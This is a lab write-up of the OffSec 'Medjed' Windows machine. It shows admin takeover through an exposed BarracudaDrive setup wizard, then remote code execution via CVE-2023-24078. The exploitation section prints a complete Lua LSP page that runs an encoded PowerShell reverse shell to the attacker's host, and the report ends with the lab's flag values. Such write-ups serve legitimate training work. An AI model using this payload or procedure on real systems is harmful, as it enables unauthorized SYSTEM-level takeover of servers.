# Lab Report - Medjed


# Overview 
---
- **Difficulty**: Intermediate
- **Community Rating**: Hard
- **Platform**: Windows
- **Link**: https://portal.offsec.com/machine/medjed-589/overview/details

## Resolution Summary 
---
A vulnerable BarracudaDrive install on port 8000 allowed us to register a new admin user, allowing us to gain an authenticated admin access to the platform. Afterwards, we could edit the Lua lsp code of the `About Page`, leading to RCE as SYSTEM.

# Information Gathering 
---
- First of all, we enumerated open ports on the target using Nmap and noticed that a web application on port 8000 was available: 
```bash
sudo nmap 192.168.144.127 -p- -vv
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Upon accessing the web application on port 8000, we discovered that `BarracudaDrive` was running, and we were able to set up an administrator account: 
```bash
http://192.168.144.127:8000/Config-Wizard/wizard/SetAdmin.lsp
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- After creating an admin account, We were able to have an authenticated access (as admin) to the web application and find the current installed version of BarracudaDrive: 
```bash
http://192.168.144.127:8000/rtl/about.lsp
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


# Exploitation 
---
- The web application was vulnerable to an RCE vulnerability (CVE-2023-24078).
- We exploited this vulnerability by editing the `About` page code and replacing it with malicious Lua lsp code.

- We started by setting up a listener: 
```bash
penelope -p 80
```

- Using the following code (Lua LSP reverse shell), we replaced the `About Page` code with a reverse shell: 
	- Source: https://github.com/the-emmons/lsp-reverse-shell
```lua
<div style="margin-left:auto;margin-right: auto;width: 350px;">

<div id="info">
<h2>Lua Server Pages Reverse Shell</h2>
<p>Delightful, isn't it?</p>
</div>

<?lsp if request:method() == "GET" then ?>
   <?lsp os.execute("cmd.exe /c powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADQANQAuADIAMQA5ACIALAA4ADAAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA") ?>
<?lsp else ?>
   You sent a <?lsp=request:method()?> request
<?lsp end ?>

</div>
```

- The About Page could be customized/edited at the URL address below. Once done, we saved the changes by clicking the `Set Custom About Page` button:
```bash
http://192.168.144.127:8000/rtl/protected/admin/customize.lsp
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Afterwards, we accessed the About Page, triggering our reverse shell and allowing us to gain directly a SYSTEM shell: 
```bash
http://192.168.144.127:8000/rtl/about.lsp
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Finally, we collected the flags: 
```powershell
cat C:\Users\jerren\Desktop\local.txt; cat C:\Users\Administrator\Desktop\proof.txt; whoami; ipconfig 
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


# Trophy 
---
**local.txt → `1acbeb78ebb61d90eb1b864a88e0a25c`**  

**proof.txt → `15f8cd58825b2e67d984db504a86d507`**
